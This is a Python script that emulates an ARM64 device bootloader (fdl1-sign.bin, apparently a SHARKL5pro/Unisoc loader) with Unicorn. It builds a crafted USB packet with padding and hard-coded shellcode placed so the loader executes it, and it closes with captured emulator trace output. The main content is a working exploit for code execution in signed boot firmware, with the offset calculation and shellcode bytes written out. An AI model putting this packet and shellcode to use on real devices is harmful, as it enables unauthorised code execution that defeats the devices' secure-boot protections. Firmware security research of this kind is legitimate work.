import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from Library.memory import memrange

from emulator import *
from unicorn.arm64_const import *
import os

path = ""
filename = os.path.join(path, "fdl1-sign.bin")
fsize = os.stat(filename).st_size

usb_out_endpoint_buf = 0x14BC0

stack = 0x4000000
# pos = stack+0x20000
a = IdaEmu(arch="aarch64", stack=stack, options={"vfp": False})
a.setData(stack, b"\x00" * 0x1000)
a.setData(0x32000000, b"\x00" * 0x1000000)
uart_reg = 0x70100000
usb_reg = 0x20200000
usb_reg2 = 0x5FFF0000
a.setData(usb_reg, b"\x00" * 0x1000)
a.setData(usb_reg2, b"\x00" * 0x1000)
a.setData(uart_reg, b"\x00" * 0x1000)

a.set_mem_hook(memrange=memrange(start=0x327D0134, access="R", value=0x40))
a.set_mem_hook(memrange=memrange(start=0x32050058, access="R", value=0x0))
a.set_mem_hook(memrange=memrange(start=0x32100030, access="R", value=0x800))
a.set_mem_hook(memrange=memrange(start=0x3210002C, access="R", value=0x0))  # PC D994
a.set_mem_hook(
    memrange=memrange(start=uart_reg + 0xC, access="R", value=0x0)
)  # Uart RDY
a.set_mem_hook(memrange=memrange(start=0x31000104, access="R", value=0x8))  # PC 73F0

a.setMemoryFileData(filename=filename, base=0x5700, offset=0x200)
a.skip(address=0x604C)
a.skip(address=0x6054)


def dmc_print_str(uc, out, args):
    r0 = args[0]
    val = a.emu.getstring(r0)
    PC = a.getReg(a.emu.REG_PC)
    print(f"dmc_print_str {hex(PC)}: {val}")


a.hook(0x63C8, dmc_print_str, 1, False)

pos = 0


def FDL_UsbGetChar(uc, out, args):
    global pos
    r0 = args[0]
    PC = a.getReg(a.emu.REG_PC)
    resp = 0
    if pos == 0:
        resp = 0x7E
    print(f"FDL_UsbGetChar {hex(PC)}: {hex(resp)}")
    pos += 1
    return resp


a.hook(0xFD90, FDL_UsbGetChar, 2, False)


def FDL_UsbWrite(uc, out, args):
    channel = args[0]
    buf = args[1]
    length = args[2]
    PC = a.getReg(a.emu.REG_PC)
    buf = a.mem_read(buf, length)
    print(f"FDL_UsbWrite {hex(PC)}: {buf.hex()}")
    return 0


a.hook(0xFD70, FDL_UsbWrite, 3, False)


def FDL_GetBootMode(uc, out, args):
    PC = a.getReg(a.emu.REG_PC)
    print(f"FDL_GetBootMode {hex(PC)}: 0x5A")
    return 0x5A


a.hook(0x5820, FDL_GetBootMode, 1, False)

idx = 0
data_exec_ptr = 0xFF54
#  packet[0] = (dmc_phy_train_lp3 + 0x3F) & 0xFFFFFFC0 = 0x962C + 0x3F & 0xFFFFFFC0 = 0x9640
#  PKT_OFFSET = packet[0] + 0x14 (content buf) + 4 bytes init b"\x7D\x00\x00\x00"
PKT_OFFSET = 0x9640 + 0x14
START_OF_SHELLCODE = data_exec_ptr - PKT_OFFSET
shellcode = b"\xaa\x7b\xbd\xa9\xfd\x03\x00\x91\x01\x10\x40\xb9\x21\x00\x80\x52\x01\x10\x00\xb9\x00\x10\x80\x52\x71\xfb\xff\x97\x20\x00\x80\x52\xfd\x7b\xc3\xa8\xc0\x03\x5f\xd6\x7e"
pkt = b"\x00" * START_OF_SHELLCODE + shellcode
data = [pkt]


def usb_handler(uc, out, args):
    global data
    global idx
    buf = args[0]
    length = args[1]
    print("usb_handler:" + bytearray(a.mem_read(usb_out_endpoint_buf, 8)).hex())
    if idx > len(data):
        a.mem_write(length, pack("<I", 0))
        return 0
    a.mem_write(buf, data[idx])
    a.mem_write(usb_out_endpoint_buf, data[idx])
    a.mem_write(length, pack("<I", len(data[idx])))
    idx += 1


a.hook(0xF460, usb_handler, 2, False)


a.skip_func(address=0xDEEC, name="regulator_set_voltage", retval=0)
a.skip_func(address=0xC448, name="dram_type_pinmux_auto_detect", retval=0)
a.break_n_jump(from_address=0x6184, to_address=0x61A0)  # Skip wait loop
a.break_n_jump(from_address=0x8818, to_address=0x88A4)  # Skip dram init
a.break_n_jump(from_address=0x88CC, to_address=0x88F8)
a.break_n_read(address=0xFC74, register=UC_ARM64_REG_W2, name="FC74")
a.break_n_read(address=0xFC20, register=UC_ARM64_REG_X1, name="usb_out_endpoint_buf")
# a.break_n_read(address=0xFCC0, register=UC_ARM64_REG_X20, name="FCC0")
print("-------")
a.setTrace(
    TraceOptions.TRACE_CODE
    | TraceOptions.TRACE_DATA_READ
    | TraceOptions.TRACE_DATA_WRITE
)
a.eFunc(0x5700, 0xF968, [])  #
# a.showTrace()
print("PC: " + hex(a.getReg(UC_ARM64_REG_PC)))
print("X0: " + hex(a.getReg(UC_ARM64_REG_X0)))
print("X1: " + hex(a.getReg(UC_ARM64_REG_X1)))
print("X20: " + hex(a.getReg(UC_ARM64_REG_X20)))
print("Packet buffer inited as:")
a.showData(fmt="<I", addr=0x14B80, count=0x6)
print("Packet buffer contains:")
a.showData(fmt="B", addr=0x9640, count=0x1000)
a.showData(fmt="B", addr=data_exec_ptr - 0x20, count=0x100)
a.showData(fmt="B", addr=data_exec_ptr, count=0x100)

"""
culling sys module...
-------
MM: Addr 0x4000000, Size: 0x1000
Mapping 0x4000000 with length 0x1000
MM: Addr 0x32000000, Size: 0x1000000
Mapping 0x32000000 with length 0x1000000
MM: Addr 0x20200000, Size: 0x1000
Mapping 0x20200000 with length 0x1000
MM: Addr 0x70100000, Size: 0x1000
Mapping 0x70100000 with length 0x1000
Mapping 0x5000 with length 0x10000
Mapping extend 0x4001000 with length 0x3000
Invalid mem read found at 0x15000 with size 0x8 at PC 0x57d0
Invalid mem read found at 0x2fd0 with size 0x8 at PC 0x602c
Skipping PC: 0x604c
Skipping PC: 0x6054
Skipping: 0xdeec:regulator_set_voltage
Skipping: 0xdeec:regulator_set_voltage
Skipping: 0xdeec:regulator_set_voltage
Skipping: 0xdeec:regulator_set_voltage
Skipping: 0xdeec:regulator_set_voltage
Skipping PC: 0x6184, jumping to 0x61a0
dmc_print_str 0x63c8: 
SHARKL5pro ddr init...

Skipping: 0xc448:dram_type_pinmux_auto_detect
Skipping PC: 0x8818, jumping to 0x88a4
Invalid mem read found at 0x5e48694b with size 0x4 at PC 0x88a4
Invalid mem read found at 0x31000014 with size 0x4 at PC 0x62e8
PC: 0x88cc
X0: 0x14b80
Packet buffer inited as:
[ 00009640, 00000000, 00013000, 00000000, 00012cc0,00000000]
"""
